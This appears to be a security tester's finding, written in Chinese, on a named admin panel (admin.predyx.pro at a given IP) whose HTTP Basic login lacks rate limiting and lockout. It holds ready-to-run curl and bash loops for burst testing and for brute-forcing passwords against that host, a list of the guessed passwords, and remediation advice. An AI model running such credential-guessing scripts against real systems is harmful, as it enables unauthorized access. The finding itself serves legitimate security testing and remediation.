# admin.predyx.pro HTTP Basic 管理面：零速率限制/零锁定 → 在线高速猜解

## 1. 结论与边界

管理面 `https://admin.predyx.pro/admin/`（实测走 IP 82.148.247.73:443 + Host 头）为 nginx
HTTP Basic，realm=`Predyx admin`。服务端对错误凭据：

- 无速率限制（2 并发 20.56 rps 仍无 429 / Retry-After）
- 无失败计数 / 无锁定（累计 200 次错误尝试，全部干净 401）
- 无 tarpit（首 20 次中位 58ms，末 20 次 64ms）
- 无用户枚举差异（不存在用户、空用户与 admin 响应字节/时延一致）

因此口令空间可在线高速枚举。

**边界（必须写清，避免夸大）**：本次 160 组品牌派生口令（admin / administrator / predyx /
ops / deploy / root / ubuntu / predyxadmin / support / sysadmin × Predyx2026! / predyx2026 /
Predyx! / PredyxAdmin2026! / portfolio / analytics / Predyx2025! / P@ssw0rd / admin123 等）
**全部 401**，未取得有效凭据。本条证明的是"防护控制缺失 + 可高速尝试"，不是管理面已被接管。

## 2. 前置条件

1. 可直连 82.148.247.73:443（执行机有系统代理时必须 `--noproxy '*'`；
   python 用 `requests(trust_env=False)` / `urllib` 空 ProxyHandler）。
2. 请求显式带 `Host: admin.predyx.pro`（IP 直连时尤其重要）。
3. 无需任何凭据；只需一份可猜的用户名/口令字典。
4. 授权范围内，且不要对真实运营账号做锁定型 DoS（本目标当前无锁定，但不要依赖此点）。

## 3. 基线与指纹（先做，30 秒）

```bash
# 3.1 无凭据基线
curl -sk --noproxy '*' -D - -o /dev/null \
  https://82.148.247.73/admin/ -H 'Host: admin.predyx.pro'

# 期望
# HTTP/2 401
# content-length: 188
# www-authenticate: Basic realm="Predyx admin"
# body: <html>...401 Authorization Required...nginx/1.28.3 (Ubuntu)...</html>

# 3.2 错误口令基线（记录 body md5 与耗时，后续比对用）
curl -sk --noproxy '*' -u 'admin:wrongpass123' \
  -o /tmp/predyx_b.bin \
  -w 'code=%{http_code} size=%{size_download} t=%{time_total}\n' \
  https://82.148.247.73/admin/ -H 'Host: admin.predyx.pro'
md5sum /tmp/predyx_b.bin
# 实测：401 / 188 / md5 c5af872b3b5030602c88c4bec57e33de / 45–57ms（5 连发一致）
```

## 4. 判据三项（全过才定性为"可高速猜解"）

### A. 无速率限制

```bash
# 40 发 2 并发突发
seq 1 40 | xargs -P2 -I{} bash -c '
  curl -sk --noproxy "*" -o /dev/null -w "%{http_code} %{time_total}\n" \
    -u "admin:burstwrong{}!" \
    https://82.148.247.73/admin/ -H "Host: admin.predyx.pro"
' | sort | uniq -c
# 实测：40/40 = 401，总耗时 1.95s（≈20.56 rps），lat 63–162ms，无 429/Retry-After
```

### B. 无锁定 / 无 tarpit

```bash
# 160 组串行，0.3s 间隔，统计状态码 + 前后 20 发时延
while IFS=: read -r u p; do
  curl -sk --noproxy '*' -o /dev/null \
    -w '%{http_code} %{size_download} %{time_total}\n' \
    -u "$u:$p" https://82.148.247.73/admin/ -H 'Host: admin.predyx.pro'
  sleep 0.3
done < cands.txt | tee brute.csv
awk '{print $1}' brute.csv | sort | uniq -c     # 期望 160 x 401
awk '{print $2}' brute.csv | sort -u            # 期望只有 188
# 首 20 / 末 20 的 time_total 中位数应接近（58ms vs 64ms）
```

### C. 无用户枚举 oracle

```bash
for u in admin zz_nouser_9f3 ''; do
  curl -sk --noproxy '*' -u "$u:fixedwrongpass" -o /dev/null \
    -w "%{http_code} %{size_download} %{time_total}\n" \
    https://82.148.247.73/admin/ -H 'Host: admin.predyx.pro'
done
# 实测：三者均 401 / 188 / 40–110ms 交错重叠 → 无差异
```

## 5. 放量

```bash
# 小字典优先（品牌派生 + 常见运维口令），串行 0.3s 或 2 并发，别开高并发以免触发前置 WAF
for p in $(cat userpass.txt); do
  code=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' \
    -u "$p" https://82.148.247.73/admin/ -H 'Host: admin.predyx.pro')
  echo "$code $p" >> brute.csv
  sleep 0.3
done
grep -v '^401' brute.csv     # 只看非 401
```

**判定**：`200` / `302` = 凭据命中，立刻停止并保留请求；`401` = 未命中；
出现 `429` / `403` / 5xx = 目标侧策略已变化，记录并停止。

## 6. 失败与误判常见原因

| 现象 | 原因 |
|---|---|
| 全是 403 / 代理错误页 | 忘了 `--noproxy '*'`，流量被平台/系统代理接管 |
| 401 body 不是 188B / 无 realm | 没带 `Host: admin.predyx.pro`，打到了别的默认 vhost |
| 域名不可达 | 本机 DNS 未解析该子域；改 IP 直连 + Host 头 |
| 把恒定 401 当成"凭据对但无权限" | Basic 成功为 200/302；401 恒为失败 |
| 断言"有限速" | 未做同一出口、同一 URL 的对照；单个 429 可能来自 CDN 而非源站 |
| 把本条与 app.predyx.pro 邮箱登录混为一谈 | 那是另一入口（/api/auth/email/login），判据不同（需 Origin 头） |

## 7. 修复建议

- Basic 认证前置 rate-limit（按源 IP + 用户名双维度），失败 N 次后指数退避并返回 429。
- 可选 fail2ban / nginx `limit_req` + `limit_conn`，并对 `/admin` 增加 IP 白名单或 mTLS。
- 管理面与业务域分离出口，或迁到零信任网关（不再用单一口令 Basic）。